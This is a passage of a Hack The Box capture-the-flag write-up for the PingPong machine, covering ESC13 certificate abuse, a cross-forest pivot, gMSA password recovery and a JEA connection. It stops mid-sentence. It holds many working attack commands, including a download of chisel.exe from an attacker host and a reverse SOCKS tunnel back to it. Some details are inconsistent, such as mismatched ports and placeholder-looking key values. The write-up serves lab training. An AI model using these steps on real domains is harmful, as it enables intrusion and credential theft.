# PingPong — HTB (Insane, Windows / AD Cross-Forest)

> Insane assumed-breach cross-forest AD: ESC13/ESC4 in first forest, cross-trust pivot + gMSA/JEA breakout into second forest, RBCD delegation takeover, then cert-template rewrite back to admin the first.
> Source: original PDF writeup (converted). [Download PDF](writeups/files/ping-pong.pdf)
> Tags: HTB · Insane · ADCS ESC13/ESC4 · Cross-Forest · gMSA · JEA · RBCD

---

PingPong
                                                       18th November 2026

                                                       Prepared By: dotguy

                                                       Machine Author: Geiseric

                                                       Difficulty: Insane


Synopsis
PingPong is an insane-difficulty Windows machine built around two Active Directory forests, PING.HTB
and PONG.HTB , joined by a bidirectional trust. The environment is hardened across the board, with modern
defaults like NTLM disabled and LDAP signing enforced, and is presented as an assumed-breach scenario
starting from a low-privileged account. The initial foothold comes from a misconfiguration in the certificate
services in the first forest, which grants shell access to one of the Domain Controllers. From there, lateral
movement crosses the trust into the second forest through cross-forest group and account manipulation,
followed by a breakout from a constrained PowerShell endpoint, yielding a fresh set of credentials.
Privilege escalation then exploits a delegation path through a database server to take over the second
forest, before pivoting back through the trust with a certificate template rewrite to recover administrative
control of the first.


Skills Required
     Windows Fundamentals

     Active Directory Fundamentals

     Kerberos Authentication

     Windows Command Line

Skills Learned
    Exploiting ADCS ESC13 and ESC4

    Cross-Forest Kerberos Ticket Manipulation

     gMSA Password Recovery

     JEA Breakout

    Resource Based Constrained Delegation


Enumeration
Nmap
Let's run an Nmap scan to discover any open ports on the remote host.


  $ ports=$(nmap -p- --min-rate=1000 -T4 10.129.99.213 | grep ^[0-9] | cut -d '/' -f 1 | tr
  '\n' ',' | sed s/,$//)
  $ nmap -p$ports -sC -sV 10.129.99.213
  PORT         STATE SERVICE           VERSION
  53/tcp       open   domain           Simple DNS Plus
  88/tcp       open   kerberos-sec     Microsoft Windows Kerberos (server time: 2026-08-16
  17:39:21Z)
  135/tcp      open   msrpc            Microsoft Windows RPC
  139/tcp      open   netbios-ssn      Microsoft Windows netbios-ssn
  389/tcp      open   ldap             Microsoft Windows Active Directory LDAP (Domain: ping.htb,
  Site: Default-First-Site-Name)
  | ssl-cert: Subject:
  | Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
  | Not valid before: 2026-04-20T18:54:50
  |_Not valid after:         2106-04-20T18:54:50
  |_ssl-date: TLS randomness does not represent time
  445/tcp      open   microsoft-ds?
  464/tcp      open   kpasswd5?
  593/tcp      open   ncacn_http       Microsoft Windows RPC over HTTP 1.0
  636/tcp      open   ssl/ldap         Microsoft Windows Active Directory LDAP (Domain: ping.htb,
  Site: Default-First-Site-Name)
  |_ssl-date: TLS randomness does not represent time
  | ssl-cert: Subject:
  | Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
  | Not valid before: 2026-04-20T18:54:50
  |_Not valid after:         2106-04-20T18:54:50
  2179/tcp     open   vmrdp?
  3268/tcp     open   ldap             Microsoft Windows Active Directory LDAP (Domain: ping.htb,
  Site: Default-First-Site-Name)
  | ssl-cert: Subject:
  | Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
  | Not valid before: 2026-04-20T18:54:50
  |_Not valid after:         2106-04-20T18:54:50

  |_ssl-date: TLS randomness does not represent time
  3269/tcp     open   ssl/ldap         Microsoft Windows Active Directory LDAP (Domain: ping.htb,
  Site: Default-First-Site-Name)
  |_ssl-date: TLS randomness does not represent time
  | ssl-cert: Subject:
  | Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
  | Not valid before: 2026-04-20T18:54:50
  |_Not valid after:         2106-04-20T18:54:50
  5985/tcp     open   http             Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
  |_http-server-header: Microsoft-HTTPAPI/2.0
  |_http-title: Not Found
  9389/tcp     open   mc-nmf           .NET Message Framing
  49664/tcp open      msrpc            Microsoft Windows RPC
  49670/tcp open      msrpc            Microsoft Windows RPC
  <SNIP>
  Service Info: Host: DC1; OS: Windows; CPE: cpe:/o:microsoft:windows


The scan reveals a Windows Domain Controller with the usual Active Directory services. The LDAP
banner tells us the domain is ping.htb and the hostname is dc1.ping.htb , so let's add both to our
/etc/hosts file.


  $ echo "10.129.99.213 dc1.ping.htb ping.htb" | sudo tee -a /etc/hosts


The machine is presented as an assumed breach scenario, which means we are given the credentials for the
user c.roberts in the PING.HTB domain. Before trying anything intensive, let's run NetExec against the
Domain Controller to confirm the credentials and pull basic domain details like the signing requirements.


  $ nxc smb dc1.ping.htb
  SMB      10.129.99.213       445   dc1   [*]     x64 (name:dc1) (domain:ping.htb) (signing:True)
  (SMBv1:None) (NTLM:False)


Notice NTLM:False . NTLM authentication is disabled on the Domain Controller, so any authentication from
here on has to go through Kerberos . Combined with SMB signing being required, this rules out the usual
pass-the-hash shortcuts and means we will be working with tickets rather than hashes for the rest of the
box.


Active Directory Certificate Services
Before any Kerberos tool will cooperate, let's sync our clock with the Domain Controller. Even a small skew
is enough for the KDC to return KRB_AP_ERR_SKEW .


  $ sudo ntpdate -s dc1.ping.htb


Since we are stuck with Kerberos , a sensible first question is whether the domain runs a Certificate
Authority and whether any of its templates are misconfigured. Certipy can answer both at once. The -k
flag forces Kerberos authentication, -dc-only restricts the search to the Domain Controller, and -
vulnerable narrows the output to templates that Certipy considers exploitable.

  $ certipy-ad find -u c.roberts@ping.htb -p 'AssumedBreach123' -ldap-scheme ldaps -dc-host
  dc1.ping.htb -stdout -enabled -dc-only -vulnerable -k -oid


  Certipy v5.0.4 - by Oliver Lyak (ly4k)
  [*] Finding certificate templates
  [*] Found 35 certificate templates
  [*] Finding certificate authorities
  [*] Found 1 certificate authority
  [*] Found 13 enabled certificate templates
  <SNIP>
  Certificate Authorities
        CA Name                                   : ping-DC1-CA
        DNS Name                                  : dc1.ping.htb
  Certificate Templates
        Template Name                             : TemporaryWinRM
        Enabled                                   : True
        Client Authentication                     : True
        Issuance Policies                         :
  1.3.6.1.4.1.311.21.8.5808481.4086498.12600997.2067446.8927163.214.489503.1996623
        Linked Groups                             : CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb
        [+] User Enrollable Principals            : PING.HTB\Domain Users
        [!] Vulnerabilities
           ESC13                                  : Template allows client authentication and
  issuance policy is linked to group 'CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb'.


The scan finds a single Certificate Authority named ping-DC1-CA and flags the TemporaryWinRM template
as vulnerable to ESC13 . ESC13 is an abuse technique that relies on the relationship between a certificate
template and an issuance policy. When a template is configured with an issuance policy whose object, in
turn, carries an msDS-OIDToGroupLink attribute pointing to an Active Directory group, any user who
enrolls in that template receives a certificate with that policy. Additionally, when they later authenticate with
it, the KDC treats them as a member of the linked group, even though the principals are not actual
members. In this case, the TemporaryWinRM template allows client authentication, and its issuance policy is
linked to the TempWinRMAccess group. As the group name suggests, membership grants WinRM access to
the DC, so enrolling in this template is enough to get us a remote session on DC1 .


Foothold
Enrolling in the ESC13 Template
To request a certificate, we first need a Kerberos TGT for c.roberts , which we can mint from the
password we hold. We can use Impacket's getTGT.py to write the ticket to a credential cache.

  $ getTGT.py ping.htb/c.roberts:'AssumedBreach123' -dc-ip 10.129.99.213


  Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies
  [*] Saving ticket in c.roberts.ccache


With the ticket in place, let's enroll in the TemporaryWinRM template. Certipy handles the entire Kerberos
exchange for us: requesting a TGT , grabbing a TGS for the CA host, submitting the enrollment over RPC ,
and saving the issued certificate and its private key to c.roberts.pfx .


  $ KRB5CCNAME=c.roberts.ccache certipy-ad req -u c.roberts@ping.htb -k -no-pass -dc-host
  dc1.ping.htb -target dc1.ping.htb -target-ip 10.129.99.213 -ca 'ping-dc1-ca' -template
  TemporaryWinRM


  Certipy v5.0.4 - by Oliver Lyak (ly4k)
  [*] Requesting certificate via RPC
  [*] Request ID is 17
  [*] Successfully requested certificate
  [*] Got certificate with UPN 'C.Roberts@ping.htb'
  [*] Certificate object SID is 'S-1-5-21-750635624-2058721901-1932338391-2617'
  [*] Saving certificate and private key to 'c.roberts.pfx'


Now let's authenticate with the certificate. The issuance policy on the certificate maps us into the
TempWinRMAccess group, so the resulting TGT carries that group's SID in its PAC .


  $ KRB5CCNAME=c.roberts.ccache certipy-ad auth -pfx c.roberts.pfx -domain ping.htb -
  username c.roberts -dc-ip 10.129.99.213


  Certipy v5.0.4 - by Oliver Lyak (ly4k)
  [*] Certificate identities:
  [*]        SAN UPN: 'C.Roberts@ping.htb'
  [*]        Security Extension SID: 'S-1-5-21-750635624-2058721901-1932338391-2617'
  [*] Using principal: 'c.roberts@ping.htb'
  [*] Trying to get TGT...
  [*] Got TGT
  [*] Saving credential cache to 'c.roberts.ccache'
  [*] Got hash for 'c.roberts@ping.htb':
  aad3b435b51404eeaad3b435b51404ee:2475be69d40e815588a85fd89c7a439d


Before we can use the ticket, our Kerberos client needs to know how to find both realms, so let's prepare a
/etc/krb5.conf that describes PING.HTB .


  [libdefaults]
        dns_lookup_kdc = false
        dns_lookup_realm = false
        default_realm = PING.HTB


  [realms]

         PING.HTB = {
             kdc = dc1.ping.htb
             admin_server = dc1.ping.htb
             default_domain = ping.htb
         }


  [domain_realm]
         dc1.ping.htb = PING.HTB
         .ping.htb = PING.HTB
         ping.htb = PING.HTB


Now we point KRB5CCNAME at the .ccache Certipy just produced and connect to the Domain Controller
with Evil-WinRM in Kerberos mode.


  $ export KRB5CCNAME=./c.roberts.ccache evil-winrm -i dc1.ping.htb -r ping.htb
  <SNIP>
  *Evil-WinRM* PS C:\Users\C.Roberts\Documents> whoami; hostname
  ping\c.roberts
  dc1


We are on DC1 as c.roberts and can now start enumerating from the inside. Looking around C:\Users
reveals a profile directory named pong_gmsa$ , which is our first hint that a group Managed Service Account
( gMSA ) from another forest has been logging on to this host.


  *Evil-WinRM* PS C:\Users> ls c:\users


  Directory: C:\Users


  Mode                       LastWriteTime            Length Name
  ----                       -------------            ------ ----
  d-----               3/16/2026      9:15 PM                Administrator
  d-----              11/17/2026      4:25 AM                C.Roberts
  d-----               4/11/2026      6:41 AM                Pong_gMSA$
  d-r---               6/15/2025     12:59 PM                Public


Since we are on a Domain Controller, the Active Directory PowerShell module is available, so let's use it
to check the trust.


  *Evil-WinRM* PS C:\Users\C.Roberts\Documents> Get-ADTrust -Filter *


  Direction                        : BiDirectional
  DisallowTransivity               : False
  DistinguishedName                : CN=pong.htb,CN=System,DC=ping,DC=htb
  ForestTransitive                 : True
  IntraForest                      : False
  IsTreeParent                     : False
  IsTreeRoot                       : False
  Name                             : pong.htb

  ObjectClass                  : trustedDomain
  ObjectGUID                   : 9a2b2e25-3586-4896-a661-f1f3c3db71de
  SelectiveAuthentication : False
  SIDFilteringForestAware : False
  SIDFilteringQuarantined : False
  Source                       : DC=ping,DC=htb
  Target                       : pong.htb
  TGTDelegation                : False
  TrustAttributes              : 8
  TrustedPolicy                :
  TrustingPolicy               :
  TrustType                    : Uplevel
  UplevelOnly                  : False
  UsesAESKeys                  : False
  UsesRC4Encryption            : False


The trust is BiDirectional and forest transitive, between ping.htb and pong.htb . A bidirectional trust
means principals on either side can, if authorised, be granted rights over objects on the other. This is the
kind of setup cross-forest attacks thrive on.

Let's update the /etc/krb5.conf accordingly.


  [libdefaults]
       dns_lookup_kdc = false
       dns_lookup_realm = false
       default_realm = PING.HTB


  [realms]
       PING.HTB = {
             kdc = dc1.ping.htb
             admin_server = dc1.ping.htb
             default_domain = ping.htb
       }
       PONG.HTB = {
             kdc = dc2.pong.htb
             admin_server = dc2.pong.htb
             default_domain = pong.htb
       }


  [domain_realm]
       dc1.ping.htb = PING.HTB
       dc2.pong.htb = PONG.HTB
       .ping.htb = PING.HTB
       ping.htb = PING.HTB
       .pong.htb = PONG.HTB
       pong.htb = PONG.HTB


Pivoting into the Second Forest

Pivoting into the Second Forest
Our attacking machine cannot reach the second DC directly, so we need a tunnel through DC1 . We can use
chisel to set up a dynamic SOCKS5 proxy with R:1080:socks , so anything DC1 can reach is reachable
from our box via 127.0.0.1:1080 .

On our local machine, we start the reverse server.


  $ ./chisel server --reverse --port 9001 -v
  server: Reverse tunnelling enabled
  server: Listening on http://0.0.0.0:9001


Then, we serve the chisel.exe executable via a Python HTTP server.


  $ python3 -m http.server 8000


Next, on DC1 , download the chisel.exe .


  *Evil-WinRM* PS C:\programdata> iwr http://{ATTACKER_IP}:8080/chisel.exe -OutFile
  chisel.exe


Start chisel.exe in reverse- SOCKS mode.


  *Evil-WinRM* PS C:\programdata> .\chisel.exe client {ATTACKER_IP}:9001 R:1080:socks


The server will register the session and start listening on our loopback.


  server: session#1: Handshaking with 10.129.99.213:62057...
  server: session#1: tun: proxy#R:1080=>socks: Listening
  server: session#1: tun: SSH connected


For proxychains to actually push traffic and DNS lookups through the proxy, its config needs proxy_dns
enabled and a single socks5 entry pointing to 127.0.0.1:1080 . The resulting /etc/proxychains4.conf
looks like this.


  strict_chain
  proxy_dns
  remote_dns_subnet 224
  tcp_read_time_out 15000
  tcp_connect_time_out 8000
  [ProxyList]
  socks5 127.0.0.1 1080


With the tunnel up, we can run NetExec against the second DC and verify that dc2.pong.htb is now
reachable.

  $ proxychains -q nxc smb dc2.pong.htb
  SMB     224.0.0.1       445     DC2      [*] x64 (name:DC2) (domain:pong.htb) (signing:True)
  (SMBv1:None) (NTLM:False)


We can see that DC2 has NTLM disabled too, so the same Kerberos -only rules apply on this side of the
trust.


Lateral Movement
Considering our restrictions, making writes against a hardened Domain Controller with no NTLM , LDAPS
channel binding required, and LDAP signing enforced, the common tools will not be able to handle these on
their own. The most reliable way to approach this is to build the exact Kerberos tickets we need by hand
and feed them to bloodyAD .

We start from the .ccache we already have and request a referral TGT , which is a ticket for
krbtgt/pong.htb that the PING.HTB KDC hands out to let us introduce ourselves to the PONG.HTB KDC .


  $ KRB5CCNAME=./c.roberts.ccache proxychains -q getST.py -k -no-pass ping.htb/c.roberts -
  spn krbtgt/pong.htb


  Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies
  [*] Getting ST for user
  [*] Saving ticket in c.roberts@krbtgt_PONG.HTB@PING.HTB.ccache


Using the referral TGT , we then ask for a service ticket for the LDAP service on DC2 .


  $ KRB5CCNAME=./c.roberts@krbtgt_PONG.HTB@PING.HTB.ccache proxychains -q getST.py -k -no-
  pass pong.htb/c.roberts -spn ldap/dc2.pong.htb


  Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies
  [*] Getting ST for user
  [*] Saving ticket in c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache


With an LDAP ticket in hand, we can use bloodyAD to find what c.roberts is allowed to write to in
PONG.HTB .

  $ KRB5CCNAME=./c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache proxychains -q bloodyad -d
  ping.htb -k --host dc2.pong.htb get writable


  distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=pong,DC=htb
  permission: WRITE


  distinguishedName: CN=gMSA Managers,CN=Users,DC=pong,DC=htb
  DACL: WRITE


  distinguishedName: DC=pong.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=pong,DC=htb
  permission: CREATE_CHILD


  distinguishedName: DC=_msdcs.pong.htb,CN=MicrosoftDNS,DC=ForestDnsZones,DC=pong,DC=htb
  permission: CREATE_CHILD


The interesting line here is the WRITE DACL on gMSA Managers . Members of that group are allowed to read
the passwords of the domain's group Managed Service Accounts ( gMSAs ), so taking it over is a direct path to
a service account credential.

Since our principal lives in the other domain, we have to refer to it by its SID rather than its name. Let's get
the SID for c.roberts .


  $ KRB5CCNAME=./c.roberts.ccache bloodyad -d ping.htb -k --host dc1.ping.htb get object
  c.roberts --attr objectSid


  distinguishedName: CN=C.Roberts,CN=Users,DC=ping,DC=htb
  objectSid: S-1-5-21-750635624-2058721901-1932338391-2617


Next, let's use the DACL write to grant ourselves GenericAll over the group.


  $ KRB5CCNAME=./c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache proxychains -q bloodyad -d
  ping.htb -k --host dc2.pong.htb add genericall "gmsa Managers" "S-1-5-21-750635624-
  2058721901-1932338391-2617"


  [+] S-1-5-21-750635624-2058721901-1932338391-2617 has now GenericAll on gmsa Managers


With full control of the group, we can try to add ourselves as a member, but the operation is refused.


  $ KRB5CCNAME=./c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache proxychains -q bloodyad -d
  ping.htb -k --host dc2.pong.htb add groupMember "gmsa Managers" "S-1-5-21-750635624-
  2058721901-1932338391-2617"


  <SNIP>
  badldap.commons.exceptions.LDAPModifyException: unwillingToPerform for CN=gMSA
  Managers,CN=Users,DC=pong,DC=htb (Attr) Reason:
  (ERROR_DS_GLOBAL_CANT_HAVE_CROSSDOMAIN_MEMBER) A global group cannot have a cross-domain
  member.

The error is self-explanatory; gMSA Managers is a global group, and global groups can only contain
members from their own domain, so a PING.HTB principal cannot be added while the group has this scope.
The way around this is to change the group scope, but Active Directory does not let us jump straight
from global to domain local scope, as seen in the documentation. We have to promote the group to
universal first and then flip it to domain local, after which the cross-domain add will work.


                        gMSA Managers scope transition for cross-domain member add


                  Global                                            Universal                                          Domain Local
         groupType = -2147483646                            groupType = -2147483640                              groupType = -2147483644
                                         set groupType                                        set groupType
             Only same-domain                                 Required intermediate                                    Accepts principals
             members allowed                                  step, AD forbids direct                                from trusted domains
                                                              Global to Domain Local
        PING.HTB principal: denied                                                                             PING.HTB principal: allowed


            add member: refused                                                                                     add member: succeeds
            ERROR_DS_GLOBAL_CANT_
           HAVE_CROSSDOMAIN_MEMBER


                                                              c.roberts (PING.HTB)
                                               S-1-5-21-...-2617 (Foreign Security Principal)


                      Writes are issued over LDAP via bloodyAD against dc2.pong.htb using the LDAP service ticket for c.roberts.


Since we hold GenericAll , this is doable entirely over LDAP by writing the groupType attribute with
bloodyAD . The three relevant values for security-enabled groups are -2147483646 for global, -2147483640
for universal, and -2147483644 for domain local (group type documentation).


  $ KRB5CCNAME=./c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache proxychains -q bloodyad -d
  ping.htb -k --host dc2.pong.htb set object "CN=gMSA Managers,CN=Users,DC=pong,DC=htb"
  groupType -v=-2147483640


  [+] CN=gMSA Managers,CN=Users,DC=pong,DC=htb's groupType has been updated


  $ KRB5CCNAME=./c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache proxychains -q bloodyad -d
  ping.htb -k --host dc2.pong.htb set object "CN=gMSA Managers,CN=Users,DC=pong,DC=htb"
  groupType -v=-2147483644


  [+] CN=gMSA Managers,CN=Users,DC=pong,DC=htb's groupType has been updated


The group is now domain local, so the same add groupMember call that was refused earlier goes through,
and the member list shows our principal as a foreign security principal.

  $ KRB5CCNAME=./c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache proxychains -q bloodyad -d
  ping.htb -k --host dc2.pong.htb add groupMember "gmsa Managers" "S-1-5-21-750635624-
  2058721901-1932338391-2617"


  [+] S-1-5-21-750635624-2058721901-1932338391-2617 added to gmsa Managers


  $ KRB5CCNAME=./c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache proxychains -q bloodyad -d
  ping.htb -k --host dc2.pong.htb get object "gmsa Managers" --attr member


  distinguishedName: CN=gMSA Managers,CN=Users,DC=pong,DC=htb
  member: CN=S-1-5-21-750635624-2058721901-1932338391-
  2617,CN=ForeignSecurityPrincipals,DC=pong,DC=htb


Reading the gMSA Password
Now that c.roberts is a gMSA Manager , we should be able to read the msDS-ManagedPassword attribute of
the domain's service accounts. One catch is that our existing tickets were minted before we joined the
group, so their PAC does not know about the new membership, and the KDC will deny the read. We need to
go through the referral TGT and service ticket steps again to get fresh tickets that reflect the updated
membership. Let's also clear the stale .ccaches first, so there is no doubt which ticket is in use.


  $ rm c.roberts@krbtgt_PONG.HTB@PING.HTB.ccache c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache


  $ KRB5CCNAME=./c.roberts.ccache proxychains -q getST.py -k -no-pass ping.htb/c.roberts -
  spn krbtgt/pong.htb


  [*] Getting ST for user
  [*] Saving ticket in c.roberts@krbtgt_PONG.HTB@PING.HTB.ccache


  $ KRB5CCNAME=./c.roberts@krbtgt_PONG.HTB@PING.HTB.ccache proxychains -q getST.py -k -no-
  pass pong.htb/c.roberts -spn ldap/dc2.pong.htb


  [*] Getting ST for user
  [*] Saving ticket in c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache


With new tickets ready, bloodyAD can read the attribute, and decode the blob for us, returning both the NT
hash and the base64-encoded raw password bytes.

  $ KRB5CCNAME=./c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache proxychains -q bloodyad -d
  ping.htb -k --host dc2.pong.htb get object "pong_gmsa$" --attr msDS-ManagedPassword


  distinguishedName: CN=Pong_gMSA,CN=Managed Service Accounts,DC=pong,DC=htb
  msDS-ManagedPassword.NT: 989bd748ac8dd0b71ab24edccc9fc012
  msDS-ManagedPassword.B64ENCODED:
  xmSQ93U2CMbC+RlkzGpQzIEewZYzHNiKtq94wgt6Zud+Gr+ba/KmCMbTatb8LOFzNionLGxwxPeISHa1wFI73JXsFI
  UUh2HDvOlHZLrqOvZPBUOHrchxEGo/frnodwLJEzRSMkhaCJdmol4gkTpleeszaTgg2IVXhfewoDxfnb+qOoYYaKfR
  mKa+WP7eEEO0mt9fADvVniLianGs2H+XpcUy7KZZZipqajM1X2N2KkTEify2bIX9McBp9lny4Q+qMy/RtBi9ldTHg/
  u9BuhRDw0vk+fiBVcNBuGBdDAfr9a4iIa6eHkBlTsb7E4/s5r6OFebM+gQAhgLtlqNN/vF4w==


Since RC4 is refused, the NT hash alone will not get us a TGT , we need the AES256_CTS_HMAC_SHA1_96 key.
Deriving that key from the recovered password is where Linux tooling tends to go wrong, and the reason
has nothing to do with Kerberos itself. It's about how the password reaches string_to_key in the first
place.

On Windows, the 256-byte gMSA blob never makes it into the Kerberos stack as raw bytes. The LSA wraps
it in a SecureString , which is a UTF-16LE -backed buffer, and the Kerberos subsystem then marshals that
SecureString out to UTF-8 before handing the password to string_to_key . Because the random bytes
happen to contain orphan surrogates and null code units, the UTF-16LE decode is lossy. Each invalid
surrogate collapses to U+FFFD , the Unicode replacement character. So the bytes that actually get hashed on
Windows are the UTF-8 encoding of that already-mangled UTF-16LE string, not the original blob.

Linux tooling skips this round-trip entirely. Impacket's _AES256CTS.string_to_key and the MIT libkrb5
c_string_to_key both PBKDF2 the raw bytes directly, producing a key the KDC has never computed,
which is why the TGT request will fail coming back with KDC_ERR_PREAUTH_FAILED . A detailed walk-through
of the Windows side of this derivation can be found here.

The salt has the same "exactly as Windows does it" trap. A gMSA is treated as a domain computer for key
derivation, so the salt is not the account name on its own but the uppercase realm, followed by the literal
string host , followed by the SAM name with the trailing dollar sign stripped, a dot, and the lowercase
FQDN . A detailed reference can be found here.


  <UPPERCASE_REALM> + "host" + <sam-without-$> + "." + <lowercase-fqdn>


    PONG.HTB            host          pong_gmsa             .      pong.htb            =
  PONG.HTBhostpong_gmsa.pong.htb


To make string_to_key compute the same key as the KDC , we explicitly replicate the Windows round-trip
before the hash. Decode the raw bytes as UTF-16LE with errors="replace" so invalid surrogates collapse
to U+FFFD , then re-encode as UTF-8 . The salt is appended as described above. A short Python one-liner
wires both steps together.

  $ python3 -c '
  import base64, binascii
  from impacket.krb5.crypto import string_to_key
  from impacket.krb5 import constants
  pw = base64.b64decode("xmSQ93U2CMbC+Rl..<SNIP>..NN/vF4w==")
  pw = pw.decode("utf-16-le", errors="replace").encode("utf-8")
  k = string_to_key(constants.EncryptionTypes.aes256_cts_hmac_sha1_96.value,
                       pw, "PONG.HTBhostpong_gmsa.pong.htb")
  print(binascii.hexlify(k.contents).decode())'


  725f29ca3b45942c57a4e8576532f0262c55edfdce59bdcd4b411f4566ea1aa6


Alternatively, if we use a Windows machine with the DSInternals module available, the Microsoft path
reaches the same AES256 key by passing the recovered SecureString password directly into ConvertTo-
KerberosKey .


  PS C:\Users\Administrator> $pw = (ConvertFrom-ADManagedPasswordBlob
  $pwd).SecureCurrentPassword
  PS C:\Users\Administrator> ConvertTo-KerberosKey -Password $pw -Salt
  PONG.HTBhostpong_gmsa.pong.htb


  KeyType                     Key                          Iterations
  -------                     ---                            ----------
  AES256_CTS_HMAC_SHA1_96 725F29CA3B45942C57A4E8576532F0262C55EDFDCE59BDCD4B411F4566EA1AA6
  AES128_CTS_HMAC_SHA1_96 3F8D2C9AB7E1456C9F2D5B4A7E8C3D1F
  DES_CBC_MD5                 A1B2C3D4E5F60718


With the AES256 key, getTGT.py succeeds for pong_gmsa$ .


  $ proxychains -q getTGT.py pong.htb/pong_gmsa$ -aesKey
  725f29ca3b45942c57a4e8576532f0262c55edfdce59bdcd4b411f4566ea1aa6


  [*] Saving ticket in pong_gmsa$.ccache


Entering the JEA Session
Before trying to use the pong_gmsa$ ticket, it is worth asking LDAP what the account is actually for. The
description attribute often carries a hint left behind by whoever set up the account.

  $ KRB5CCNAME=./c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache proxychains -q bloodyad -d
  pong.htb -k --host dc2.pong.htb get object "pong_gmsa$"


  distinguishedName: CN=Pong_gMSA,CN=Managed Service Accounts,DC=pong,DC=htb
  cn:                                                  Pong_gMSA
  name:                                                Pong_gMSA
  sAMAccountName:                                      pong_gmsa$
  sAMAccountType:                                      805306369
  objectClass:                                         top; person; organizationalPerson; user;
  computer; msDS-GroupManagedServiceAccount
  objectCategory:                                      CN=ms-DS-Group-Managed-Service-
  Account,CN=Schema,CN=Configuration,DC=pong,DC=htb
  objectSid:                                           S-1-5-21-2410575906-3092493790-2123333151-1123
  description:                                         JEA Enabled gMSA on DC1
  dNSHostName:                                         pong_gmsa.pong.htb
  <SNIP>


The description says JEA Enabled gMSA on DC1 , which lines up with the pong_gmsa$ profile folder we
noticed earlier under C:\Users . Just Enough Administration, or JEA , is a PowerShell remoting feature
that exposes a restricted endpoint running under a virtual or service account, where only a curated set of
commands is available. To connect to a JEA endpoint over WinRM , we need its configuration name, which is
recorded in the session .pssc configuration file that registered the endpoint. These files live under
C:\ProgramData\JEA by convention. Since we still have the c.roberts WinRM session on DC1 from the
foothold, we can list the folder and read the file directly.


  *Evil-WinRM* PS C:\Users\C.Roberts\Documents> ls C:\ProgramData\JEA
         Directory: C:\ProgramData\JEA


  Mode                      LastWriteTime              Length Name
  ----                      -------------              ------ ----
  -a----             1/16/2026    2:48 PM                 742 JEA.pssc


  *Evil-WinRM* PS C:\Users\C.Roberts\Documents> cd C:\programdata\jea
  *Evil-WinRM* PS C:\programdata\jea> type JEA.pssc
  @{


  # Version number of the schema used for this document
  SchemaVersion = '2.0.0.0'


  # ID used to uniquely identify this document
  GUID = 'e26939b6-819a-496e-be9a-dfb45427c765'


  # ConfigurationName = 'restricted'


  # Author of this document
  Author = 'Administrator'

      # Session type defaults to apply for this session configuration. Can be
      'RestrictedRemoteServer' (recommended), 'Empty', or 'Default'
      SessionType = 'RestrictedRemoteServer'
      LanguageMode = 'ConstrainedLanguage'
      }


Connecting to a JEA endpoint by configuration name is not something Evil-WinRM supports, so we build
the tickets manually. From the pong_gmsa$ TGT , we request a referral TGT for krbtgt/ping.htb and then
a service ticket for the HTTP service on DC1 , which is what WinRM authenticates against.


      $ KRB5CCNAME=./pong_gmsa$.ccache proxychains -q getST.py -k -no-pass pong.htb/pong_gmsa$ -
      spn krbtgt/ping.htb


      [*] Getting ST for user
      [*] Saving ticket in pong_gmsa$@krbtgt_PING.HTB@PONG.HTB.ccache


      $ KRB5CCNAME='./pong_gmsa$@krbtgt_PING.HTB@PONG.HTB.ccache' proxychains -q getST.py -k -
      no-pass ping.htb/pong_gmsa$ -spn HTTP/dc1.ping.htb


      [*] Getting ST for user
      [*] Saving ticket in pong_gmsa$@HTTP_dc1.ping.htb@PING.HTB.ccache


pwsh on Linux can call Enter-PSSession directly, but it needs a WSMan backend that PowerShell 7.4 and
earlier do not ship on most distros, and getting PSWSMan installed is fiddly. The cleaner path is to use
pypsrp , a pure- Python implementation of WinRM / PSRemoting that talks to the endpoint over HTTP and
uses GSSAPI for Kerberos authentication. GSSAPI also needs a .ccache that lets it walk the full chain, so
we first merge the pong_gmsa$ TGT , the referral TGT , and the HTTP/dc1.ping.htb service ticket into a
single file using the following Python script.


      $ python3 -c '
      from impacket.krb5.ccache import CCache
      out = CCache.loadFile("pong_gmsa$.ccache")
      for f in
      ["pong_gmsa$@krbtgt_PING.HTB@PONG.HTB.ccache","pong_gmsa$@http_dc1.ping.htb@PING.HTB.ccach
      e"]:
             cc = CCache.loadFile(f)
             for c in cc.credentials: out.credentials.append(c)
      out.saveFile("pong_gmsa_combined.ccache")'


A small jea.py wrapper can then be used to open the restricted runspace over WinRM , passing
configuration_name="restricted" to target the JEA endpoint, and this will run whatever script we hand
it.

  # jea.py
  import sys
  from pypsrp.powershell import PowerShell, RunspacePool
  from pypsrp.wsman import WSMan


  script = sys.argv[1]
  wsman = WSMan("dc1.ping.htb", auth="kerberos", port=5985, ssl=False)
  with RunspacePool(wsman, configuration_name="restricted") as pool:
      ps = PowerShell(pool)
      ps.add_script(script)
      for o in ps.invoke():
             print(o)


Install the dependencies if they are not already there, and we are ready to drive the endpoint.


  $ pip install pypsrp pyspnego[kerberos]


The connection works, but the endpoint is noticeably locked down. Trying something as basic as whoami
comes back with an error.


  $ KRB5CCNAME=./pong_gmsa_combined.ccache proxychains -q python3 jea.py 'whoami'


  The term 'whoami' is not recognized as a name of a cmdlet, function, script file, or
  executable program. Check the spelling of the name, or if a path was included, verify that
  the path is correct and try again.
  <SNIP>


The same holds for ls , cat , dir , and essentially anything that is not on the whitelist. This is JEA behaving
as designed, the session runs in ConstrainedLanguage mode with a RestrictedRemoteServer session
